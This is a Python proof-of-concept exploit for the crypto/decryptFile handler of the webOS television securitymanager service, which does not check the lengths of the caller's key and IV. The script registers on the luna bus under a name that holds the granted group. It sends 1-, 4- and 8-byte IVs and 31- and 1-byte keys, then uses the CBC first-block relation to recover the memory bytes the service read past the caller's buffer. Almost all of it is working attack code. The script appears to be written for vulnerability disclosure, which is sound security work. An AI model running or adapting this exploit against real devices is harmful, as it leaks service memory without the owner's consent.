#!/usr/bin/env python3
"""crypto/decryptFile uses 32 key bytes and 16 IV bytes whatever length the caller sends.

Run this on the television with /usr/bin/python3.10 (or the python3 of the
device), as any user. If you run it as root, every bus call and every file
operation comes from a forked child that first drops to --uid/--gid (default
505, the uid of the web application runtime). No step needs root.

The crypto/decryptFile handler of securitymanager (com.webos.service.sm)
passes the caller's encKey and IV to EVP_CipherInit_ex with
EVP_aes_256_cbc. That call reads exactly 32 key bytes and 16 IV bytes. The
handler does not compare either length with what the caller supplied. A short
value makes the cipher read past the end of its buffer. Some builds pass the
JSON strings as they are ("raw"); others base64-decode them into a buffer of
strlen+1 bytes first ("base64"). The script detects which one it talks to.

The service writes the decrypted file as root, mode 0644, so the caller can
read it. In CBC mode the first plaintext block is D(C1) XOR IV. With the
right key, the caller knows D(C1), so the first output block gives back all
16 IV bytes the service used, including the bytes past the end of the
caller's value. The other blocks and the padding do not depend on the IV.

The child registers as --name (default com.webos.rm.client.<nonce>, a name
that holds the "all" group, which decryptFile provides). Then:

  0 control  an ungranted name must be refused by the hub.
  1 cipher   a full 32-byte key and 16-byte IV must decrypt the file. This
             finds the encoding and proves the setup.
  2 IV       the same file with a 1, 4 and 8 byte IV. The output must decrypt
             (blocks 2 and later match), and the script prints the 16 IV
             bytes the service used. Bytes after the ones the caller sent
             came from memory past the end of the caller's value.
  3 key      a file encrypted under (31 caller bytes + 0x00) is decrypted
             with a 31-byte encKey. Success means the service took a 32nd
             key byte from past the end of the caller's value.
  4 key      a 1-byte encKey. The service accepts it and runs the cipher
             with 31 bytes of memory past the end of that byte.

PASS means: steps 2 and 3 decrypt as described.

Everything is created under --workdir (default /tmp/smdecrypt-<nonce>) and is
removed at the end.
"""

import argparse
import base64
import json
import os
import random
import shutil
import string
import sys

SM = "com.webos.service.sm"
DECRYPT_URI = "luna://%s/crypto/decryptFile" % SM
PLAIN = b"decryptFile block one 0123456789" + b"block two and three ABCDEFGHIJKL"

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. The hub finds the role of the caller from
# /proc/<pid>/exe. The shipped role of /usr/bin/python3.10 is
# "type": "regular", so the hub applies the normal access-control groups.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=15):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it does anything. This clears all capabilities. The result
    records the uid and CapEff of the child, so the output shows the drop.
    """
    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def compact(text):
    return "".join((text or "(no reply)").split())


def accepted(reply):
    return '"returnValue":true' in compact(reply)


class Aes(object):
    """AES-256-CBC encryption with the libcrypto of the device (ctypes)."""

    NAMES = ("/usr/lib/libcrypto.so.3", "/usr/lib/libcrypto.so.1.1", "/lib/libcrypto.so.3",
             "/lib/libcrypto.so.1.1", "libcrypto.so.3", "libcrypto.so.1.1", "libcrypto.so")

    def __init__(self):
        import ctypes
        self.ct = ctypes
        self.lib = None
        for n in self.NAMES:
            try:
                self.lib = ctypes.CDLL(n)
                break
            except OSError:
                continue
        if self.lib is None:
            raise RuntimeError("libcrypto not found")
        self.lib.EVP_CIPHER_CTX_new.restype = ctypes.c_void_p
        self.lib.EVP_aes_256_cbc.restype = ctypes.c_void_p
        self.lib.EVP_CIPHER_CTX_free.argtypes = [ctypes.c_void_p]
        self.lib.EVP_EncryptInit_ex.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
                                                ctypes.c_char_p, ctypes.c_char_p]
        self.lib.EVP_EncryptUpdate.argtypes = [ctypes.c_void_p, ctypes.c_char_p,
                                               ctypes.POINTER(ctypes.c_int), ctypes.c_char_p,
                                               ctypes.c_int]
        self.lib.EVP_EncryptFinal_ex.argtypes = [ctypes.c_void_p, ctypes.c_char_p,
                                                 ctypes.POINTER(ctypes.c_int)]

    def encrypt(self, key, iv, data):
        ct, lib = self.ct, self.lib
        assert len(key) == 32 and len(iv) == 16
        ctx = lib.EVP_CIPHER_CTX_new()
        out = ct.create_string_buffer(len(data) + 32)
        n1, n2 = ct.c_int(0), ct.c_int(0)
        lib.EVP_EncryptInit_ex(ctx, lib.EVP_aes_256_cbc(), None, key, iv)
        lib.EVP_EncryptUpdate(ctx, out, ct.byref(n1), data, len(data))
        tail = ct.cast(ct.addressof(out) + n1.value, ct.c_char_p)
        lib.EVP_EncryptFinal_ex(ctx, tail, ct.byref(n2))
        lib.EVP_CIPHER_CTX_free(ctx)
        return out.raw[:n1.value + n2.value]


def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def printable(n):
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n)).encode()


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.rm.client.poc" + nonce,
                    help="service name that holds the group decryptFile provides "
                         "(default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--workdir", default="/tmp/smdecrypt-" + nonce,
                    help="scratch directory, created and removed (default: %(default)s)")
    ap.add_argument("--encoding", choices=("auto", "raw", "base64"), default="auto",
                    help="how the handler reads encKey and IV (default: auto)")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the app steps when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the app steps when run as root (default 505)")
    ap.add_argument("--keep", action="store_true", help="do not remove --workdir at the end")
    args = ap.parse_args()

    wd = args.workdir

    def control():
        body = {"encryptedFilePath": wd + "/none", "decryptedFilePath": wd + "/none.out",
                "encKey": "A", "IV": "A", "encSize": 16}
        return Bus(args.control_name).call(DECRYPT_URI, json.dumps(body))

    ctl = run_as(args.uid, args.gid, control)
    print("0 control  uid=%s CapEff=%s name=%s" % (ctl.get("uid"), ctl.get("capeff"),
                                                   args.control_name))
    print("           reply: %s" % compact(ctl.get("result", ctl.get("error"))))
    if HUB_DENIAL not in (ctl.get("result") or ""):
        print("INCONCLUSIVE: the hub did not refuse the control name.")
        return 2

    def attack():
        aes = Aes()
        os.makedirs(wd, 0o755)
        bus = Bus(args.name)
        seq = [0]
        log = []

        def enc_field(mode, raw):
            return raw.decode() if mode == "raw" else base64.b64encode(raw).decode()

        def decrypt(label, mode, ciphertext, key, iv):
            seq[0] += 1
            src = "%s/in-%02d.bin" % (wd, seq[0])
            dst = "%s/out-%02d.bin" % (wd, seq[0])
            with open(src, "wb") as fh:
                fh.write(ciphertext)
            body = {"encryptedFilePath": src, "decryptedFilePath": dst,
                    "encKey": enc_field(mode, key), "IV": enc_field(mode, iv),
                    "encSize": len(ciphertext)}
            reply = compact(bus.call(DECRYPT_URI, json.dumps(body)))
            data = None
            if os.path.exists(dst):
                with open(dst, "rb") as fh:
                    data = fh.read()
                st = os.stat(dst)
                owner = "uid=%d mode=%s" % (st.st_uid, oct(st.st_mode & 0o777))
            else:
                owner = "no output file"
            log.append({"label": label, "mode": mode, "keylen": len(key), "ivlen": len(iv),
                        "request": {"encKey": body["encKey"], "IV": body["IV"]},
                        "reply": reply, "owner": owner})
            return reply, data

        # 1 cipher: full key and IV, in each encoding until one decrypts.
        modes = ("raw", "base64") if args.encoding == "auto" else (args.encoding,)
        mode = None
        for m in modes:
            key = printable(32) if m == "raw" else os.urandom(32)
            iv = printable(16) if m == "raw" else os.urandom(16)
            c = aes.encrypt(key, iv, PLAIN)
            reply, data = decrypt("1 cipher   32-byte key, 16-byte IV (%s)" % m, m, c, key, iv)
            log[-1]["ok"] = data == PLAIN
            if data == PLAIN:
                mode = m
                break
        out = {"log": log, "mode": mode, "iv": [], "key31": None, "key1": None}
        if mode is None:
            return out

        # 2 IV: right key, short IV. Output block 1 = D(C1) XOR IV_used.
        key = printable(32) if mode == "raw" else os.urandom(32)
        iv_enc = printable(16) if mode == "raw" else os.urandom(16)
        c = aes.encrypt(key, iv_enc, PLAIN)
        d1 = xor(PLAIN[:16], iv_enc)                   # D_K(C1)
        for n in (1, 4, 8):
            short = printable(n) if mode == "raw" else os.urandom(n)
            reply, data = decrypt("2 IV       %d-byte IV" % n, mode, c, key, short)
            row = {"n": n, "sent": short.hex(), "reply": reply, "used": None, "ok": False}
            if data and len(data) == len(PLAIN) and data[16:] == PLAIN[16:]:
                used = xor(data[:16], d1)
                row["used"] = used.hex()
                row["ok"] = used[:n] == short
            out["iv"].append(row)

        # 3 key: 31 caller bytes; the file is encrypted under those + 0x00.
        k31 = printable(31) if mode == "raw" else os.urandom(31)
        iv = printable(16) if mode == "raw" else os.urandom(16)
        c = aes.encrypt(k31 + b"\x00", iv, PLAIN)
        reply, data = decrypt("3 key      31-byte encKey", mode, c, k31, iv)
        out["key31"] = {"reply": reply, "ok": data == PLAIN}

        # 4 key: one byte.
        one = printable(1) if mode == "raw" else os.urandom(1)
        c = aes.encrypt(printable(32), iv, PLAIN)
        reply, data = decrypt("4 key      1-byte encKey", mode, c, one, iv)
        out["key1"] = {"reply": reply, "plain": data == PLAIN}
        return out

    res = run_as(args.uid, args.gid, attack)
    print("  app      uid=%s CapEff=%s name=%s" % (res.get("uid"), res.get("capeff"), args.name))
    out = res.get("result")
    rc = 1
    if out is None:
        print("ERROR: %s" % res.get("error"))
    else:
        for e in out["log"]:
            print("%-40s encKey=%r IV=%r" % (e["label"], e["request"]["encKey"], e["request"]["IV"]))
            print("%-40s reply=%s output=%s" % ("", e["reply"], e["owner"]))
        if out["mode"] is None:
            print("INCONCLUSIVE: the full-length control did not decrypt in any encoding.")
            return 2
        print("  encoding of encKey/IV on this build: %s" % out["mode"])
        for r in out["iv"]:
            print("2 IV       sent %2d byte(s) %-18s used %s" % (r["n"], r["sent"], r["used"]))
            if r["used"]:
                used = bytes.fromhex(r["used"])
                print("           bytes 0..%d = the caller's IV; bytes %d..15 = %s (not sent)"
                      % (r["n"] - 1, r["n"], used[r["n"]:].hex()))
        print("3 key      31-byte encKey decrypts a file made with key+0x00: %s"
              % out["key31"]["ok"])
        print("4 key      1-byte encKey: reply=%s" % out["key1"]["reply"])
        iv_ok = out["iv"] and all(r["ok"] for r in out["iv"])
        if iv_ok and out["key31"]["ok"]:
            print("PASS: decryptFile used 16 IV bytes for a 1, 4 and 8 byte IV and 32 key bytes "
                  "for a 31-byte key. The IV bytes past the caller's value are printed above.")
            rc = 0
        else:
            print("FAIL: the short IV or short key did not decrypt as described.")

    if not args.keep:
        run_as(args.uid, args.gid, lambda: shutil.rmtree(wd, ignore_errors=True))
        if os.getuid() == 0:
            shutil.rmtree(wd, ignore_errors=True)
        print("cleanup    %s removed: %s" % (wd, not os.path.exists(wd)))
    return rc


if __name__ == "__main__":
    sys.exit(main())
